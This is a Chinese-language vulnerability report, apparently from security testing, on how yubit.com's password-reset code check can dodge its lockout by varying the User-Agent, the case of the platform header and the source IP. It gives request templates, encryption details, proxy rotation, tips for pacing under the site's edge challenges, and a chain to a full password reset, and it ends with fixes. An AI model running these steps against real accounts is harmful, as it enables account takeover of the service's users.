# yubit 找回密码验码：UA / platform 大小写 / 源 IP 三重分桶导致锁定与配额无限绕过

入口：`POST https://www.yubit.com/mapi/user/public/v1/user-certifications`（找回密码邮箱验码，成功即签发 reset_token）

## 一、结论

错误计数桶键 = (规范化邮箱, **原始 platform 请求头字节**, **原始 User-Agent 字符串**, **真实客户端 IP**)。
四个维度里后三个都由客户端/网络侧决定，且无枚举约束：

- platform 做白名单校验时按**小写归一化**，但计数时按**原始字节**区分大小写 → 同一平台值有多个独立桶；
- User-Agent 完全不校验格式，任意字符串（含 junk UA）都是新桶；
- 真实源 IP 由服务端取 TCP 源，`X-Forwarded-For` 不参与分桶，但换代理出口即清零。

同一 UA 连打 5 次错码：

```
left_times: 4 → 3 → 2 → 1 → {"code":20000089,"message":"user login locked, please try again at 4 hours after"}
```

换任一维度立刻回到 `{"code":20007009,"data":{"left_times":4},"message":"The verification code is incorrect. Please enter it again."}`。

结论：**「5 次错码 / 4 小时锁定」的防凭据强度验证配额与本接口的锁定完全失效。**

## 二、前置条件

1. 443 可达；该接口公开，**无需 Cookie / Token**。
2. 请求体为站点前端 RSA-OAEP-**SHA256** 信封：`{"data":"<base64(密文)>"}`。
   公钥从前端 chunk 的 `publicKeyPEM-prod` 取（本次 `MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAtRCvmdlqQ5jyPhKOMOo7...`）；
   明文字节 >约 190B 时按 ~114B 分块分别加密后拼接。
3. 明文：`{"type":"email","email":"<自控邮箱>","verify_code":"000000"}`。
   未注册邮箱同样进入计数逻辑，测试无需注册；**但必须用自控邮箱，锁是真锁**。
4. 请求头：`Host: <目标域名>`、`platform: <变体>`、`Origin/Referer: https://www.yubit.com`；
   建议走 EdgeOne 回源 IP + `Connection: close` 规避坏 pod；串行 ≥2.5s，过快会撞边缘 403/567 挑战（那是边缘层，不计入应用配额）。
5. 验证 IP 维度需要一个可切换出口的代理池，出口 IP 用 `/mapi/user/public/v1/ban-area/check` 的 `clientIP` 回显确认。

## 三、复现步骤

### A. 基线：打满 pcweb 桶

```
POST /mapi/user/public/v1/user-certifications HTTP/1.1
Host: <TARGET>
platform: pcweb
Content-Type: application/json
Connection: close

{"data":"<RSA-OAEP({\"type\":\"email\",\"email\":\"<自控邮箱>\",\"verify_code\":\"000000\"})>"}
```

→ 4 次 `{"code":20007009,"data":{"left_times":4→3→2→1}}`
→ 第 5 次 `HTTP 200 {"code":20000089,"message":"user login locked, please try again at 4 hours after"}`

### B. UA 维度（主判据之一）

pcweb 已锁死状态下，只换 User-Agent：

| UA | 结果 |
|---|---|
| `Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148 yubit/3.2.1` | `left_times=4`，同 UA 再 4 次 → 3→2→1→`20000089` |
| 同上但 `yubit/3.2.1` → `yubit/3.2.113` | `left_times=4` |
| 默认浏览器 UA 末尾追加 ` zzqlydoqh` | `left_times=4`，同串再 1 次 → 3 |
| 默认浏览器 UA 末尾追加 ` zzq38kzfs` | `left_times=4` |
| `zzq-BCYYmYVEOU`（无任何 UA 结构） | `left_times=4` |

结论：桶键取**原始 UA 字符串**，不看格式、不做归一化，可无限构造。

排除多实例干扰：同一 UA 串的计数在 EdgeOne 两个回源 IP（43.174.57.187 / 43.159.106.108）之间连续延续（uaA 3/2/1 两 IP 交替；ua_r1 4→3 两 IP 交替）⇒ 服务端共享计数器，不是单 pod 内存态。

### C. platform 大小写维度（174 桶）

白名单校验按小写归一化通过，计数按原始字节分桶：

```
platform: PCWEB / PcWeb / pcWeb   → 均 {"code":20007009,"data":{"left_times":4}}（各自从 4 起步，随后 3/2/1 独立走到 20000089）
platform: H5 / IOS / ANDROID / PC → 均 left_times=4
```

实测可用桶数（大小写变体组合）：

```
pcweb 32 + h5 2 + android 128 + ios 8 + pc 4 = 174 个桶
```

不扩容的对照（排除假阳性）：

```
platform: "pc web"（内部空格） → {"code":20000117}   # 白名单拒绝，不入桶
platform: WEB                  → {"code":20000117}
platform: "pcweb " / "pcweb\t"  → 与 pcweb 同桶，直接 20000089（尾随空白被 HTTP 层裁剪）
```

逐桶验证方法：pcweb 先锁死 → 换 pcWeb 得 `left_times=3`（说明该变体此前已用 1 次，是独立桶而非重置）→ 继续 2/1→`20000089`，同时旧桶仍 `20000089`。

### D. 源 IP 维度（额度随 IP 线性无上限）

```
同一邮箱、platform=pcweb，经代理池换一个出口 IP（clientIP 189.28.218.67）提交 1 次错码
→ {"code":20007009,"data":{"left_times":4}}
```

而同一 platform 在直连出口 213.165.37.239 上已经是 `20000089`。
固定出口 142.163.26.62、platform=PC 连续三次 → `left_times` 4/3/2（同 IP 内状态单调持久）。

对照（XFF 不入键）：伪造 `X-Forwarded-For: 203.0.113.77` / `198.51.100.9` → 全部仍 `20000089`。

### E. 维度相乘

`platform: h5` + 新 UA → `left_times=4`（h5 的默认 UA 桶此前已剩 1）。platform 与 UA 两个客户端可控维度是**相乘**关系。

## 四、额度量化

```
每 (邮箱, 源 IP) 每 4h = 174 桶 × 5 次 = 870 次
总额度 = 870 × 可用出口 IP 数 / 4h，随 IP 数无上限
```

仅受网关访问频控（`26200006`，约每 3s 1 次量级）约束。6 位码空间 10^6，单 IP 单窗口仍不足以盲猜，但：

- 「5 次即锁 / 锁 4 小时」这层防护对**已持有或泄露验证码**的一方完全无阻断作用；
- 单 IP 内可把某邮箱的额度放大 2~3 个数量级，配合 IP 轮换可跨数量级放大；
- 与 `POST /mapi/user/public/v2/reset-password` 不校验 verify_code（finding #4239）串联 → 完整改密链；本接口成功校验即返回 `reset_token`。

## 五、否证清单（这些都**不**参与分桶）

pcweb 锁定态下逐项各发 1 次错码，全部仍 `20000089`（计数未重置）：

- `Cookie: did=<uuid>` / `Cookie: sid=<uuid>` / 两者同时
- `Cookie: risk-token=<随机24字符>` / `Header risk-token: <随机24字符>`
- `Lang: zh-CN` + `Accept-Language: zh-CN`
- `X-Client-Tag: <随机>`
- `Origin: https://evil.example` + `Referer: https://evil.example/x`
- 邮箱大小写变体、platform 前后空白（被裁剪）、`X-Forwarded-For`

## 六、常见失败原因

1. 没先打满一个桶就换维度 → 看到 `left_times=4` 分不清「新桶」和「本来没消耗」。
2. platform 用了白名单外的值（`web`/`mini`/内部空格）→ `20000117`，被误判成「分桶不成立」；实际是没进计数逻辑。
3. platform 大小写变体试了 `PcWeb` 却得到 `left_times=3` 就以为失败 —— 那是该变体之前被消耗过 1 次，仍是独立桶，继续打即可到 `20000089`。
4. 用 RSA PKCS#1 v1.5 或 SHA-1 OAEP、或不分块 → 解密失败，看不到 `left_times`。
5. 高频请求撞 EdgeOne 403/567 挑战页，误当成应用层锁定；降频到 ≥2.5s 串行。
6. 以为换 XFF 就能扩容 —— 服务端取真实 TCP 源，必须真的换出口 IP。
7. 用了真实用户邮箱 —— 锁定真实生效，务必自控邮箱。
8. 拿不到真实 6 位码做闭环时（发码接口需极验 v3，可能 `error_113`），可以先只交错码证明分桶与额度扩容；「真码在新桶通过」在同接口同 handler、同 `left_times` 字段下由 finding #291 已在 platform 维度证过一次（UA/IP 桶为同构推断）。

## 七、证据位置

- finding #299（UA + platform 大小写 + IP，62 条请求 / 54 次错码）：`/opt/artex/data/tasks/10/i6435/{ev.jsonl,w.py,w2.py,runA-H.py}`，2026-11-18 14:50–15:20 UTC
- 前序 finding（UA 桶首批，28 条请求）：`/opt/artex/data/tasks/10/i6479/{ev.jsonl,t2.py,t3.py,t4.py,t5.py}`，2026-11-18 14:52–15:01 UTC
- 同族：platform 分桶三接口总览见 kb `yubit-mapi-user-certifications-platform-header-bucket-lockou`（finding 297 / 291 / 301）

## 八、修复建议

计数键只能用服务端可信维度（规范化邮箱 + 真实源 IP + 服务端会话标识），
platform 与 UA 这类客户端声明值不应进入桶键；大小写变体说明校验与计数用了两套取值路径，应统一在入口处归一化后再使用；
锁定应作用于凭据（账号+验证码）本身，且 IP 轮换不应清零账号级计数（需叠加账号级长周期计数）。